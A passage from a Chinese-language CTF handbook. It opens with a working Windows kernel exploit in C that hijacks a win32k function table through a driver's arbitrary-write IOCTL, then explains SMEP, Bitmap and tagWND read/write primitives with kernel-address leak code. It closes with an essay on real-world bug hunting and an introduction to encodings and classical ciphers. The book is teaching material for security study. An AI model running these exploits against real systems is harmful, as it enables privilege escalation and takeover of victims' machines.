extern "C" NTSTATUS NtQueryIntervalProfile(IN KPROFILE_SOURCE ProfileSource, OUT PULONG Interval);
extern "C" NTSTATUS D3DKMTAcquireKeyedMutex(PVOID *Arg1);

PVOID leak_nt_module(VOID) {
    DWORD ReturnLength = 0;
    PSYSTEM_MODULE_INFORMATION ModuleBlockPtr = NULL;
    NTSTATUS Status = 0;
    DWORD i = 0;
    PVOID ModuleBase = NULL;
    PCHAR ModuleName = NULL;

    Status = NtQuerySystemInformation(SystemModuleInformation, NULL, 0, &ReturnLength);
    ModuleBlockPtr = (PSYSTEM_MODULE_INFORMATION)HeapAlloc(GetProcessHeap(),
        HEAP_ZERO_MEMORY, ReturnLength);
    Status = NtQuerySystemInformation(SystemModuleInformation, ModuleBlockPtr,
        ReturnLength, &ReturnLength);
    if (!NT_SUCCESS(Status)) {
        printf("NtQuerySystemInformation failed %x\n", Status);
        return NULL;
    }

    for (i = 0; i < ModuleBlockPtr->ModulesCount; i++) {
        PVOID ModuleBase = ModuleBlockPtr->Modules[i].ImageBaseAddress;
        PCHAR ModuleName = ModuleBlockPtr->Modules[i].Name;
        if(!strcmp("\crSystemRoot\crSystem32\crwin32k.sys", ModuleName))
            return ModuleBase;
    }
    return NULL;
}

int main() {
    HANDLE hDevice = NULL;
    CONTROL_PACKET Packet = {0};
    DWORD BytesReturn = 0;
    LPVOID Address = NULL;
    PVOID NtBase = NULL;

    NtBase = leak_nt_module();
    hDevice = CreateFile(DEVICE_SYMBOLIC_NAME, GENERIC_ALL, 0, 0,
        OPEN_EXISTING, FILE_ATTRIBUTE_SYSTEM, 0);
    if (hDevice == INVALID_HANDLE_VALUE) {
        DWORD ErrorCode = GetLastError();
        printf("CreateFile = %d\n", ErrorCode);
        return 0;
    }

    Address = VirtualAlloc(NULL, 0x1000, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    RtlCopyMemory(Address, "\xCC\xCC", 2);

    Packet.Parameter._AAW.Where = (INT64)NtBase + 0x2d5670;
    Packet.Parameter._AAW.What = (INT64)Address;
    if (!DeviceIoControl(hDevice, WAA_CTL_CODE, &Packet, sizeof(Packet),
        &Packet, sizeof(Packet), &BytesReturn, 0)) {
        DWORD ErrorCode = GetLastError();
        printf("DeviceIoControl = %d\n", ErrorCode);
        return 0;
    }

    D3DKMTAcquireKeyedMutex(NULL);
    system("pause");
    return 0;
}
```

在此利用中，通过`NtQuerySystemInformation`泄漏了`win32k.sys`模块的基地址，然后计算函数表的地址并通过写入任意地址进行劫持。

### 6.9.2.6 内核缓解措施与读写原语

自 Windows 7 以来，每一代 Windows 操作系统版本都为内核漏洞保护增加了更多的缓解措施，例如 NULL 解引用保护、`NonPagedPoolNX`、Intel SMEP、Intel Secure Key、`int 0x29`和 Win32K Filter 等。SMEP（管理模式执行保护）是 Intel 在 CPU 中引入的一种漏洞缓解措施，旨在防止在特权 Ring0 模式下执行 Ring3 地址空间中的代码。Intel 在 2011 年的 Ivy Bridge 中引入了 SMEP 功能，但 Windows 操作系统直到 Windows 8 才支持它。

让我们看看 SMEP 的细节。首先，Intel 在`CR4`寄存器的第 20 位设置了 SMEP 开关，参见图 6.60。如果启用了 SMEP，尝试在 Ring0 特权下执行用户模式地址空间中的代码将被拒绝，参见图 6.61。

![图 6.60](img/506531_1_En_6_Fig60_HTML.png)

**图 6.60** SMEP 的结构

![图 6.61](img/506531_1_En_6_Fig61_HTML.png)

**图 6.61** `CR4.SMEP`的含义



与此同时，自 Windows 8.1 起，内核地址泄露函数受到了限制，这些限制是通过进程完整性级别控制实现的。在 Windows 操作系统中，进程或其他内核对象的安全性由自主访问控制列表（DACL）管理。进程完整性级别可视为 DACL 的一个特殊项，它同样位于进程令牌中。

进程完整性级别分为系统级、高级、中级、低级和不受信任级。对于内核利用而言，它们主要限制在较低完整性级别下通过这些函数访问内核信息。

由于这些缓解措施，一方面内核地址难以泄露，另一方面也难以为 shellcode 分配合适的内存。尽管结合内存破坏漏洞仍可能利用内核地址漏洞，但成本相对较高。因此，攻击者在利用内核时倾向于不使用 shellcode，而是寻求通过获取读写原语来利用漏洞，即将漏洞转化为无限制的任意地址（绝对或相对）读写操作，然后通过读写任意地址实现最终利用。

这里我们简要介绍历史上出现过的两种经典内核读写原语：Bitmap 原语和 tagWND 原语。

从前面的分析很容易想到，要实现任意内核内存读写的效果，只需在内核空间中找到一些内核对象。这些内核对象需要具有某些指针域或长度字段，例如在浏览器利用技术中经常使用 Array 作为获取内存读写原语的方式，因为 Array 对象通常具有一个长度字段和一个指向数据存储缓冲区的指针。当这些对象的指针或长度字段被控制时，就实现了任意内存读写的目的。当然，内核空间中的目标对象不仅需要满足条件，还需要能够在用户空间中被访问。Bitmap 就是这样一种 GDI 对象，其结构如下，其中存在一个指针域`pvScan0`。

```c
typedef struct _SURFOBJ {
    DHSURF dhsurf;
    HSURF hsurf;
    DHPDEV dhpdev;
    HDEV hdev;
    SIZEL sizlBitmap;
    ULONG cjBits;
    PVOID pvBits;
    PVOID pvScan0;
    LONG lDelta;
    ULONG iUniq;
    ULONG iBitmapFormat;
    USHORT iType;
    USHORT fjBitmap;
} SURFOBJ;
```

`SetBitmapBits`是一个源自`gdi32.dll`模块的 Win32 API 函数，可以直接从用户状态调用。该函数的内核实现是`NtGdiSetBitmapBits`，其中存在以下代码。

```c
pjDst = psurf->SurfObj.pvScan0;
pjSrc = pvBits;
lDeltaDst = psurf->SurfObj.lDelta;
lDeltaSrc = WIDTH_BYTES_ALIGN16(nWidth, cBitsPixel);
while (nHeight--) {
    memcpy(pjDst, pjSrc, lDeltaSrc);
    pjSrc += lDeltaSrc;
    pjDst += lDeltaDst;
}
```

可以看出，`SURFOBJ`对象中的`pvScan0`参数被直接用作缓冲区的指针。类似地，在对应的内核函数`NtGdiGetBitmapBits`的 Win32 API 函数`GetBitmapBits`中也存在类似的代码，如下所示，它直接从`pvScan0`域读取数据作为缓冲区指针并返回给用户状态。

```c
pjSrc = psurf->SurfObj.pvScan0;
pjDst = pvBits;
lDeltaSrc = psurf->SurfObj.lDelta;
lDeltaDst = WIDTH_BYTES_ALIGN16(nWidth, cBitsPixel);
while (nHeight--) {
    RtlCopyMemory(pjDst, pjSrc, lDeltaDst);
    pjSrc += lDeltaSrc;
    pjDst += lDeltaDst;
}
```

与 Bitmap 类似，`tagWND`是一个表示内核中窗口的 GUI 对象，其结构如下。

```c
typedef struct tagWND {
    struct tagWND *parent;
    struct tagWND *child;
    struct tagWND *next;
    struct tagWND *owner;
    void *pVScroll;
    void *pHScroll;
    HWND hwndSelf;
    HINSTANCE hInstance;
    DWORD dwStyle;
    DWORD dwExStyle;
    UINT wIDmenu;
    HMENU hSysMenu;
    RECT rectClient;
    RECT rectWindow;
    LPWSTR text;
    DWORD cbWndExtra;
    DWORD flags;
    DWORD wExtra[1];
} WND;
```

在 Windows 各种数据结构的设计中，变长缓冲区通常表示为一个单位长度的数组，并辅以数据长度字段。在`tagWND`中，`wExtra`字段表示一个尾部变长的缓冲区，而`cbWndExtra`字段表示一个长度字段。通过修改这两个字段，可以读写任意地址。

PEB（进程环境块）位于进程的用户空间，保存了大量关于进程的信息。在用户状态下，段寄存器`GS`始终指向 TEB，因此可以轻松获取 PEB 的位置。在 PEB 中，存在一个名为`GdiSharedHandleTable`的字段，它是一个结构化数组，参见图 6.62。

![Fig. 6.62](img/506531_1_En_6_Fig62_HTML.png)

图 6.62

PEB 的结构数组

`GdiSharedHandleTable`数组中的结构是`GDICELL64`。

```c
typedef struct {
    PVOID64 pKernelAddress;
    USHORT wProcessId;
    USHORT wCount;
    USHORT wUpper;
    USHORT wType;
    PVOID64 pUserAddress;
} GDICELL64;
```

其中`pKernelAddress`字段指向 Bitmap 对象的地址。泄露示例代码如下。

```c
typedef struct {
    PVOID64 pKernelAddress;
    USHORT wProcessId;
    USHORT wCount;
    USHORT wUpper;
    USHORT wType;
    PVOID64 pUserAddress;
} GDICELL64, *PGDICELL64;

PVOID leak_bitmap(VOID) {
    INT64 PebAddr = 0, TebAddr = 0;
    PGDICELL64 pGdiSharedHandleTable = NULL;
    HBITMAP BitmapHandle = 0;
    INT64 ArrayIndex = 0;

    BitmapHandle = CreateBitmap(0x64, 1, 1, 32, NULL);
    TebAddr = (INT64)NtCurrentTeb();
    PebAddr = *(PINT64)(TebAddr+ 0x60);
    pGdiSharedHandleTable = *(PGDICELL64*)(PebAddr + 0x0f8);
    ArrayIndex = (INT64)BitmapHandle & 0xffff;
    return pGdiSharedHandleTable[ArrayIndex].pKernelAddress;
}
```

TEB 结构中`ProcessEnvironmentBlock`字段的偏移量`0x60`字节指向关联的 PEB，参见图 6.63。

![Fig. 6.63](img/506531_1_En_6_Fig63_HTML.png)

图 6.63

TEB 的结构

TEB 结构中`GdiSharedHandleTable`字段的偏移量是`0xf8`，参见图 6.64。

![Fig. 6.64](img/506531_1_En_6_Fig64_HTML.png)

图 6.64

TEB 的结构

`CreateBitmap`函数在句柄的低位返回一个索引值数组。

在`user32.dll`模块中存在一个名为`gSharedInfo`的全局指针变量。

```c
typedef struct _SHAREDINFO {
    PSERVERINFO psi;
    PHANDLEENTRY aheList;
    ULONG_PTR HeEntrySize;
    PDISPLAYINFO pDisplayInfo;
    ULONG_PTR ulSharedDelta;
    WNDMSG awmControl[31];
    WNDMSG DefWindowMsgs;
    WNDMSG DefWindowSpecMsgs;
} SHAREDINFO, *PSHAREDINFO;
```

`aheList`字段指向一系列`HANDLEENTRY`结构，这些结构实际上是从内核空间直接映射的，因此在该结构中`phead`字段实际上指向`UserHandleTable`的地址。

```c
typedef struct _HANDLEENTRY {
    PHEAD phead; // 指向对象的指针。
    PVOID pOwner; // PTI 或 PPI
    BYTE bType; // 对象句柄类型
    BYTE bFlags; // 标志
    WORD wUniq; // 访问计数。
} HANDLEENTRY, *PHE;
```

整个泄露过程的代码如下。

```c
PVOID leak_tagWND(VOID) {
    HMODULE ModuleHandle = NULL;
    PSHAREDINFO gSharedInfoPtr = NULL;

    ModuleHandle = LoadLibrary(L"user32.dll");
    gSharedInfoPtr = GetProcAddress(ModuleHandle, "gSharedInfo");
    return gSharedInfoPtr->aheList;
}
```

`gSharedInfo`是`user32`模块导出的一个变量，可以直接获取。这也相对简单，不再详细描述。

### 6.9.3 参考文献

*   BlackHat USA 2017: Taking Windows 10 Kernel Exploitation To The Next Level

*   Defcon 25: Demystifying Kernel Exploitation By Abusing GDI Objects

*   BlackHat USA 2016: Attacking Windows By Windows

*   ReactOS Project: ReactOS Project Wiki

*   Pavel Yosifovich, Alex Ionescu, Mark Russinovich: Windows Internals

*   Intel: Intel® 64 and IA-32 Architectures Software Developer’s Manual

## 6.10 从 CTF 到真实世界的 PWN



CTF 已经存在了 20 多年，即使是经验丰富的“老棍”也是从新手成长起来的。就像电竞选手最终会退役一样，大多数 CTF 选手在毕业后也会选择逐渐淡出，因为他们无法再投入太多精力到比赛中。不再参加比赛并不意味着“老棍”放弃了信息安全。相反，他们将现实世界视为一个大型 CTF，以真实的软件作为挑战，去寻找真正的漏洞。

与 CTF 挑战相比，现实世界的漏洞挖掘有很大不同。刚接触挑战的 CTF 参与者常常发现难以适应。对于那些接触过 CTF 并在 PWN 方向上已经站稳脚跟的人来说，第一次进行现实世界漏洞挖掘时，最重要的是要有耐心，因为 CTF 比赛通常由于赛制原因持续约 48 小时，而单个 PWN 挑战可以在更短的时间内解决，通常在 24 小时内。这要求选手快速识别漏洞并编写代码来利用它们。然而，对现实世界中大型复杂程序进行几天毫无成果的研究，会极大地消磨一个人的耐心，最终导致他们放弃。要处理现实世界中这些大型复杂的程序，需要做好投入数月甚至数年时间的准备。此外，CTF 挑战是可解的，但真实软件并非如此。发现漏洞却因各种原因无法利用的情况并不少见。只有保持耐心和毅力，才能取得成果。

CTF 与现实的第二个区别是目标环境。由于比赛条件的限制，CTF 中的 PWN 挑战主要集中在 Linux 网络服务上，即菜单式挑战。然而，在现实中，攻击者必须面对更复杂和奇特的环境，其中可能涉及 Windows Server、操作系统内核、浏览器、物联网等，每一次漏洞挖掘都是一个新的挑战。只有不断学习，保持挑战未知的勇气，才能避免在利用漏洞的过程中停滞不前。

我曾在 CS: GO 游戏中进行过一段时间的漏洞挖掘，我将以此为例分享现实世界漏洞挖掘与 CTF 的区别。

首先，漏洞挖掘过程更依赖于信息收集。虽然 CTF 比赛中也会收集各种信息，但现实情况是，需要花费数天甚至数周的时间来学习和理解目标环境以及所使用的架构知识。例如，在开始挖掘 CS: GO 的漏洞之前，你需要知道这款游戏是使用起源引擎制作的，并且需要对起源引擎有透彻的了解，包括开发手册、之前发现的漏洞、在会议和博客上发表的关于起源引擎的研究和分析，甚至包括插件作者对游戏进行的逆向工程。

其次，攻击面分析：CTTF 挑战是专门为利用漏洞而编写的程序，没有太多额外代码，并且由于成本限制，代码量无法与真实软件相比。对于 CTF PWN 挑战，参与者通常会从头到尾分析程序，找到漏洞，然后开始编写利用脚本。现实世界的漏洞挖掘通常需要进行攻击面分析。这是因为现实世界的软件通常非常庞大，而且很多代码是无法被攻击到的。例如，一些软件功能需要特殊配置才能使用，一些需要身份验证的网络服务在不知道用户名和密码的情况下只能使用有限的功能。因此，我们需要进行攻击面分析，以识别容易受到攻击的代码并重点关注它们。

例如，CS: GO 客户端游戏有三个攻击面：(1) 搭建恶意服务器与客户端通信；(2) 使用恶意客户端与他人进行在线游戏，然后通过语音或聊天攻击其他客户端；(3) 上传恶意地图、模组、插件等供他人下载以进行攻击。

经过攻击面分析，可以发现需要关注的点并不多。首先是网络通信协议，其次是客户端对音频和聊天消息的解析，第三是地图、MOD 等数据的加载和解析。这些部分的代码最容易受到攻击。诸如 3D 计算、处理用户输入等部分的优先级则低得多。

在完成所有这些准备工作后，就开始了最长的代码审计/逆向工程过程。由于起源引擎十多年前曾发生过代码泄露，代码已经发生了很大变化，但整体架构保持不变，因此可以结合源代码和逆向工程来更快地进行漏洞挖掘。与 CTF 在 48 小时内结束不同，我对 CS: GO 的逆向工程和漏洞挖掘持续了大约一个月。

通常，在 CTF 中逆向一个 PWN 的时间少于编写利用脚本所消耗的时间。在实际漏洞挖掘中，逆向所需的时间远长于利用漏洞所需的时间。此外，CTF 中的挑战有预设的解决方案，可以按照作者的思路进行利用，但实际漏洞挖掘中没有预设的解决方案，这意味着存在无法利用的漏洞，可能是在默认配置下无法执行漏洞代码，或者无法绕过保护机制。尤其是在当今漏洞缓解措施不断更新的环境下，单个漏洞往往无法被利用。通常需要结合多个漏洞才能实现远程代码执行，这在 0day 攻击中通常被称为利用链。我在 CS: GO 代码中发现了超过 10 个漏洞，但到目前为止，我还没有能够组成一个完整的利用链，以在 Windows 10 上稳定地远程攻击 CS: GO 客户端。

与 CTF 利用的另一个明显区别是，在现实中，利用漏洞时通常可以参考其他研究人员关于如何利用漏洞的想法。这是因为程序中经常存在一些函数、构造等，可以帮助攻击者利用漏洞。在这种情况下，参考之前研究人员进行的一些利用示例可能会非常有收获。

尽管实际漏洞挖掘与 CTF 有很大不同，但利用哲学、基础知识和逆向基础将保持不变。只要稍加适应和耐心，我相信读者将能够收获他们的 0day 漏洞。

## 6.11 总结

作者接触二进制漏洞始于 CTF，和许多人一样，他经历了参加 CTF 和进行实际安全研究的过程。

1.  CTF 与实际漏洞挖掘的区别

参加 CTF 和挖掘实际漏洞主要有两个区别：平台和视角。



首先，平台不同，CTF 中的漏洞挑战主要集中在 Linux 下的 PWN，尽管从 2018 年开始，出现了更贴近真实漏洞的挑战，但 Linux 仍然是主要基调。我也曾被问到，为什么已经工作的安全研究员中，做 Linux PC 安全研究的人这么少。事实上，Windows 和 Linux 平台之间并无优劣之分，但安全研究工作需要考虑覆盖范围和影响力等因素。对于 PC 端，安全研究员通常关注微软、谷歌、苹果、Adobe 等公司的主流产品，因为这些产品用户众多，一旦出现问题，影响更为广泛。此外，在 CTF 中学到最重要的不是特定技能，而是快速学习的能力，或者说，培养快速学习的能力比掌握某些特定技能更重要。而且，这种能力在大多数 CTF 参与者身上都存在，因为 CTF 挑战多变，常常要求参与者快速掌握他们从未接触过的东西。因此，Linux 和 Windows 之间的平台差异并非阻碍 CTF 参与者成为安全研究员的不可逾越的鸿沟。

其次，视角不同。实际的漏洞利用有时可能比 CTF 更简单。由于 CTF 比赛的时间限制，漏洞挑战更侧重于利用，为此挑战设计者常常会设计各种限制，并刻意编写代码，以便选手能通过各种技术绕过这些限制。在实际的二进制漏洞研究工作中，利用只是研究过程中相对较小的一部分。一方面，实际的二进制漏洞往往具有较为通用的利用方式。更重要的是，由于真实软件的规模和复杂性巨大，研究人员需要投入大量时间进行代码分析和漏洞挖掘。

CTF 中对漏洞的深入分析非常少，主要是因为 CTF 中的漏洞是人为设计的。CTF 挑战中的大部分代码都是为了构造漏洞或使其可被利用而设计的。因此，在做 PWN 挑战的过程中，很少出现需要长时间分析代码以找到漏洞，并分析更多代码才能利用漏洞的情况。

实际的漏洞挖掘则不同。它常常需要数天甚至数月的工作才能找到一个漏洞。但事情并未就此结束。像堆溢出这样的漏洞，往往需要花费与弄清内存结构并按需布置内存同样多的精力去分析更多代码。

##### 实际漏洞研究

务必跟进每一轮漏洞披露。很可能存在你尚未意识到的新攻击面，研究漏洞公告是了解同行们在挖掘什么、哪些地方存在漏洞、哪些地方不值得深入的最有效方式。

此外，一些重要会议的主题、业内权威人士的分享也值得关注。

© 作者，经 Springer Nature Singapore Pte Ltd. 独家许可，2022
Nu1L Team
CTFer 手册
[`doi.org/10.1007/978-981-19-0336-6_7`](https://doi.org/10.1007/978-981-19-0336-6_7)

# 7. 密码学

Nu1L Team^(1  )(1)Nu1L Team，中国上海

除了 Web 和二进制，CTF 中另一个重要的挑战类别是 Crypto（密码学）。密码学是一门古老的学科，随着人们对信息保密性的日益追求而发展，并已成为现代网络安全的基石。近年来，CTF 中密码学挑战的难度不断增加，其占比也在上升。与 Web 和二进制挑战相比，密码学考验参与者的基础知识，并要求较高的数学知识、逻辑思维能力和分析能力。

CTF 中的密码学挑战形式多样，包括但不限于：为特定密码系统提供大量密文，并利用统计模式分析明文；提供一个存在弱点的自定义密码系统，参与者需要分析弱点并恢复明文；或者提供一个弱加密/解密系统的交互界面，参与者需要利用密码系统的弱点来揭示某些敏感信息。

本章从编码开始，然后介绍经典密码系统，接着介绍现代密码系统中最具代表性的以及 CTF 中常见的分组密码、流密码和公钥密码系统，最后介绍密码学在 CTF 中的其他常见应用。（本章中的一些编码和密码系统介绍参考了相关维基百科条目：[`​wikipedia.​org/​`](https://wikipedia.org/)。）

由于篇幅限制，本章无法涵盖所有密码系统的原理，而是侧重于介绍基本概念和解题方法。本章所需的预备知识包括初等数学、基础数论和抽象代数。

## 7.1 编码

### 7.1.1 编码的概念

编码和解码是一个相当广泛的话题，涉及计算机处理信息的基本方式。最常用的编码是 ASCII（美国信息交换标准代码），它包含国际通用的大小写字母、数字、常用标点符号等，是互联网的通用编码。

另一种广为人知的编码是摩尔斯电码，它是一种间歇信号码，是早期电信的一种形式。与仅使用 0 和 1 两种状态的二进制码不同，摩尔斯电码由以下部分组成。

*   点（•）：基本单位。

*   划（―）：长度为 3 个点。

*   字母或数字内点与划之间的间隔：长度为 2 个点。

*   字母（或数字）之间的间隔：长度为 7 个点。

这种编码方案（图 7.1）可以将书面字符转换为信号，极大地方便了电报系统的通信。

![图 7.1](img/506531_1_En_7_Fig1_HTML.png)

图 7.1

摩尔斯电码

一般来说，编码的目的是对原始信息进行处理以便于传输、存储等。然而，与加密不同，编码并非旨在隐藏信息，也不使用密钥等额外信息；只需知道编码方法即可获取原始内容。

### 7.1.2 Base 编码家族

1.  Base64



Base64 是一种基于 64 个可打印字符来表示二进制数据的方法。2⁶ = 64，因此每 6 位为一个单元，对应一个可打印字符。3 个字节有 24 位，对应 4 个 Base64 单元，这意味着 4 个可打印字符可以表示 3 个任意二进制数据字节。在 Base64 中，可打印字符包括字母 A 到 Z、a 到 z 和数字 0 到 9，共 62 个字符，以及`+`和`/`字符。Base64 常用于只能处理文本数据的场景，以表示、传输和存储一些二进制数据，包括 MIME 电子邮件、XML 复杂数据等。

转换时，3 个字节的数据依次放入一个 24 位缓冲区，第一个字节占据高位（参见图 7.2，图片来自 Wikipedia-base64）。对于不足 3 字节的数据，缓冲区中剩余的位用零填充。每次取出 6 位，并根据其值从`ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/`中选择对应的字符，直到所有输入数据转换完毕。如果原始数据长度不是 3 的倍数，且剩余 1 个输入数据字节，则在编码结果后添加 2 个“=”；如果剩余 2 个输入数据字节，则添加 1 个“=”。因此，识别 Base64 编码的一种方法是查看末尾是否有“=”。然而，这种方法并非通用；当编码字符的长度恰好是 3 的倍数时，编码结果末尾没有“=”。

![](img/506531_1_En_7_Fig2_HTML.png)

图 7.2 base64 编码

### 7.1.2 其他 Base 编码

##### Base32 和 Base16

Base 编码家族中还有 Base32 和 Base16，但 Base32/Base16 的目的与 Base64 相同，只是具体的编码规则不同。

Base32 编码将二进制文件转换为由 32 个 ASCII 字符组成的文本：`ABCDEFGHIJKLMNOPQRSTUVWXYZ234567`。

Base16 编码将二进制文件转换为由 16 个字符组成的文本，即 0-9 和 A-F，这实际上就是十六进制编码。

##### uuencode

uuencode 源自“unix-to-unix 编码”，是 UNIX 系统用于从 UUCP 邮件系统传输二进制数据的一种编码方案。uuencode 以 3 个字节为单位对输入字符进行编码。如果剩余字符不足 3 字节，则用 0 填充不足部分。与 Base64 类似，uuencode 将 3 个字节分成四组十进制数，每组数字范围为 0 到 63（参见图 7.3，图片来自 Wikipedia-uuencode）。每个数字加上 32 后，结果恰好落在 ASCII 可打印字符的范围内。

![](img/506531_1_En_7_Fig3_HTML.png)

图 7.3 uuencode

图 7.4 展示了 uuencode 编码后的字符，你可以看到 uuencode 的特点：大量特殊符号。

![](img/506531_1_En_7_Fig4_HTML.png)

图 7.4 uuencode 的结果

##### xxencode

xxencode 与 Base64 类似，但使用不同的转换表：`+-0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz`。只是多了一个“-”字符，并移除了“/”字符，并且 xxencode 在末尾使用“+”进行填充，而 Base64 使用“=”。

### 7.1.3 其他编码

##### URL 编码

URL 编码也称为百分号编码。URL 通过对字符的 ASCII 码进行编码来表示字符，首先将字符的 ASCII 码表示为两个十六进制数字，然后在前面加上转义字符“%”，前提是该字符在特定上下文中具有特殊含义，并且必须在 URI 中用于其他目的。非 ASCII 字符需要先转换为 UTF-8 字节序，然后每个字节按上述方式表示。例如，由于“/”在 URI 中用作路径分隔符，它是一个具有特殊含义的保留字符。如果该字符需要出现在 URI 的路径组件中，则应使用“%2F”或“%2f”代替“/”。

##### jjencode 和 aaencode

jjencode 和 aaencode 都是编码 JavaScript 代码的方式。前者将 JS 代码编码为仅包含符号的字符串，而后者将 JS 代码编码为常见的表情符号，这本质上是对 JS 代码的混淆。jjencode 和 aaencode 的示例如图 7.5 和 7.6 所示。

![](img/506531_1_En_7_Fig5_HTML.png)

图 7.5 jjencode 的结果

![](img/506531_1_En_7_Fig6_HTML.png)

图 7.6 aaencode 的结果

### 7.1.4 编码总结

本节介绍了许多编码方案，这只是编码方案世界的冰山一角。然而，很少有 CTF 比赛会呈现各种各样的烧脑编码挑战。通常，CTF 不会专门考察记忆各种编码方案的能力，因此你不需要浪费时间去记忆这些，当在 CTF 中遇到它们时，你只需在 Google 上搜索即可。

## 7.2 古典密码

古典密码是一种密码学方案，其中大多数加密是通过移位或替换完成的，有时是两者的混合。古典密码在历史上广泛使用，但在现代已不常见。通常，古典密码系统由一个字母表（例如 A-Z）和一个操作规则或操作装置组成。古典密码是简单的密码系统，在今天几乎不可信。

### 7.2.1 线性映射

#### 凯撒密码

在古典密码中，凯撒密码是最简单且最广为人知的加密技术之一。它是一种替换加密方案，其中明文中的字母被替换为字母表中向后（或向前）偏移固定数量的字母。例如，当偏移量为 3 时，所有字母 A 将被替换为 D，B 替换为 E，依此类推。这种加密方法以罗马共和国时期的尤利乌斯·凯撒命名，他曾用此方法与他的将军们通信。

以下是凯撒密码加密和解密的公式，其中`x`是待处理的文本，`n`是密钥（即偏移量）。

![$$ {E}_n(x)=\left(x+n\right)\operatorname{mod}26 $$](img/506531_1_En_7_Chapter_TeX_Equa.png)

![$$ {D}_n(x)=\left(x-n\right)\operatorname{mod}26 $$](img/506531_1_En_7_Chapter_TeX_Equb.png)

凯撒密码是一种非常容易破解的密码，即使在只有密文的情况下也是如此。当我们知道（或猜测）密文中使用了简单的替换，但不确定它是否是凯撒密码时，我们可以通过频率分析或模式词分析等方法来确定它是否是凯撒密码。

当我们知道（或猜测）一条秘密消息使用了凯撒密码，但不知道其偏移量时，解决方案就更简单了。由于使用凯撒密码加密的字符通常是字母，因此密码中可能使用的偏移量也是有限的。例如，使用 26 个字母的英语，最大偏移量为 25（偏移 26 等于偏移 0，即无变换），因此可以通过穷举法轻松破解。

#### 维吉尼亚密码



维吉尼亚密码是一种加密字母文本的密码学算法，它使用一系列凯撒密码，是多表替换密码的一种简单形式。在凯撒密码中，字母表中的每个字母都有一个固定的偏移量，例如，偏移量为 3 时，A 转换为 D，B 转换为 E。维吉尼亚密码由一系列具有不同偏移量的凯撒密码组成。加密过程非常简单，假设明文是 `ATTACKATDAWN`，密钥是 `LEMON`。首先，重复密钥并形成密钥流，使其长度与明文相同（`LEMONLEMONLE`）。

$$ K={\mathrm{key}}_1+{\mathrm{key}}_2+{\mathrm{key}}_3+\cdots $$

然后根据密钥的每个字节加密明文。如果第一个字节是 `L`，即第 12 个字母，则偏移量为 `12 − 1=11`。对于第一个明文字节 `A`，加密后的密文应为 `(A + 11) mod 26`，即 `L`。重复此步骤，我们可以得到最终的密文 `LXFOPVEFRNHR`。

通常，破解维吉尼亚密码有一些方法：你可以寻找在密文中出现多次的连续字符子串，密钥长度必须是它们之间间隔的因数；或者你可以寻找一些常见单词，如“the”。当然，也有一些可用的工具（例如 [`​atomcated.​github.​io/​Vigenere/​`](https://atomcated.github.io/Vigenere/)，该网站为中文），当你遇到维吉尼亚密码时，可以直接使用这些在线工具进行破解。

### 7.2.2 固定替换

1.  **培根密码**

    培根密码是由弗朗西斯·培根发明的一种隐写术，其中明文中的每个字母在加密时被转换为一组五个字母，如图 7.7 所示。

    ![](img/506531_1_En_7_Fig7_HTML.png)

    图 7.7 培根密码

2.  **猪圈密码**

    猪圈密码是一种基于网格的简单替换密码。图 7.8 展示了与字母配对的猪圈密码符号。例如，如果明文“X marks the spot”被加密，结果如图 7.9 所示。

    ![](img/506531_1_En_7_Fig8_HTML.png)

    图 7.8 猪圈密码

    ![](img/506531_1_En_7_Fig9_HTML.png)

    图 7.9 猪圈密码的加密结果

### 7.2.3 移位密码

1.  **栅栏密码**

    栅栏密码是一种将明文分成每组 *N* 个字符，然后连接每组第一个字符以形成字符串的方法。对于加密，假设明文是“wearefamily”，密钥是“4”，密钥“4”用于将明文分成每组四个字符，“wear || efam || ily”。然后依次取出每组的第一、第二和第三个字母，形成“wei || efl || aay || rm”，然后将它们连接起来得到密文“weieflaayrm”。

2.  **曲线密码**

    曲线密码是一种不太常见的密码系统。曲线密码的密钥实际上是表格的列数和曲线路径。例如，如果明文是“THISISATESTTEXT”，首先将文本填入矩阵（图 7.10）；然后根据预先约定的路径从表格中取出字符。你可以得到密文“ISTXETTSTHISETA”（图 7.11）。

    ![](img/506531_1_En_7_Fig10_HTML.png)

    图 7.10 明文

    ![](img/506531_1_En_7_Fig11_HTML.png)

    图 7.11 密文

### 7.2.4 古典密码总结

我们不得不佩服古人对于各种古典密码的智慧。然而，大多数 CTF 比赛很少将古典密码的加解密作为挑战的核心。如果你遇到一个从未见过的古典密码，可以在谷歌上搜索，或者尝试一些工具，如 Ciphey ([`​github.​com/​Ciphey/​Ciphey`](https://github.com/Ciphey/Ciphey)) 或 CyberChef ([`​gchq.​github.​io/​CyberChef/​`](https://gchq.github.io/CyberChef/))。

## 7.3 分组密码

在密码学中，分组密码，也称为分组加密，是一种对称密码算法，它将明文分成多个等长的块，并使用确定性算法和对称密钥对每个块单独进行加密或解密。分组密码是一种极其重要的加密方案。例如，`DES` 和 `AES` 被美国政府批准为标准加密算法，广泛应用于从电子邮件加密到银行交易转账的各个领域。

本质上，分组密码可以理解为一种特殊的替换密码，只不过它一次替换一个块。由于明文空间很大，不可能为不同的密钥生成与明文对应的密码表，只能使用特定的解密算法来恢复明文。

### 7.3.1 常见操作模式

在密码学中，分组密码的操作模式允许使用相同的分组密码密钥加密多个数据块。分组密码本身只能加密长度等于密码块长度的单个数据块。为了加密更长的数据，必须首先将数据分成几个独立的块。通常，最后一个数据块需要使用适当的填充来扩展以匹配块大小。操作模式描述了加密每个数据块的过程，并且通常使用额外的初始化向量（`IV`）进行随机化以确保安全性。

对操作模式的研究过去包括数据完整性保护，即如果某些字节被修改，密码的错误传播特性。后续研究将完整性保护视为密码学中一个完全独立于密码系统的目标。一些现代操作模式以高效的方式结合了加密（机密性）和认证，这被称为认证加密。

#### 7.3.1.1 ECB

ECB（电子密码本）是最简单的操作模式，其中每个明文块被独立加密成密文（图 7.12）。如果明文的长度不是块大小的倍数，则需要使用某种特定方法进行填充。如果明文是 *P*，密文是 *C*，加密算法是 *E*，解密算法是 *D*，那么 ECB 模式下的加密和解密过程可以表示如下。

$$ {C}_i=E\left({P}_i\right)\kern5.5em {P}_i=D\left({C}_i\right) $$

ECB 模式的缺点是相同的明文块被加密成相同的密文块，因此数据模式没有得到很好的隐藏。在某些情况下，这种方法不能提供严格的数据机密性，因此不建议用于密码协议。

![](img/506531_1_En_7_Fig12_HTML.png)

图 7.12 ECB

#### 7.3.1.2 CBC

